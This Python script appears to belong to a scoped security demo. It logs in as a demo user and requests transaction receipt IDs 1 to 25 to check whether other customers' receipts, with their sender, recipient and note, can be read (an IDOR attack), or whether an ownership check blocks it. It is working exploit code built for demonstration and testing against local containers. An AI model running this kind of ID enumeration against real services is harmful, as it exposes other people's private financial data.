from html import unescape
import re

from cli import Result
from cli import TargetError
from cli import demo_login
from cli import main_guard
from cli import preflight
from scope import ScopedSession
from scope import base_url

NAME = "IDOR"
MAX_ID = 25  # seed data has 6 transactions; scanning a few more covers new ones


def field(html, label):
    match = re.search(rf"<dt>{label}</dt><dd>(.*?)</dd>", html, re.S)
    return (
        unescape(re.sub(r"<[^>]+>", "", match.group(1))).strip()
        if match
        else "?"
    )


def run(mode):
    preflight(ScopedSession(), mode)
    session = ScopedSession()
    if not demo_login(session, mode, "alice"):
        raise TargetError(
            "cannot log in as demo user alice; restart the containers to reset the data"
        )
    base = base_url(mode)

    # alice's own receipts are the ones linked from her History page
    own = sorted(
        {
            int(i)
            for i in re.findall(
                r"/transactions/(\d+)", session.get(base + "/transactions").text
            )
        }
    )

    statuses, pages = {}, {}
    for tx_id in range(
        1, MAX_ID + 1
    ):  # the attack: change the number in the URL
        reply = session.get(f"{base}/transactions/{tx_id}")
        if reply.status_code not in (200, 404):
            raise TargetError(
                f"unexpected HTTP {reply.status_code} for /transactions/{tx_id}"
            )
        statuses[tx_id], pages[tx_id] = reply.status_code, reply.text

    own_ok = [i for i in own if statuses.get(i) == 200]
    leaked = [
        i for i in sorted(statuses) if statuses[i] == 200 and i not in own
    ]
    others = [i for i in statuses if i not in own]
    evidence = [
        f"alice's own receipts: {own}; all readable: {own_ok == own}",
        f"receipts that are not alice's but opened by changing the ID: {leaked or 'none'}",
    ]
    for tx_id in leaked[:3]:
        html = pages[tx_id]
        evidence.append(
            f"#{tx_id}: {field(html, 'From')} to {field(html, 'To')}, "
            f"note {field(html, 'Note')[:40]!r}"
        )
    if leaked:
        return Result(NAME, mode, True, evidence)
    evidence.append(f"all {len(others)} other IDs answered HTTP 404")
    return Result(
        NAME,
        mode,
        False,
        evidence,
        f"blocked by ownership check, got 404 for all {len(others)} IDs that are not alice's",
    )


if __name__ == "__main__":
    main_guard(
        "attack_idor.py", "IDOR demo (reading other customers' receipts)", run
    )
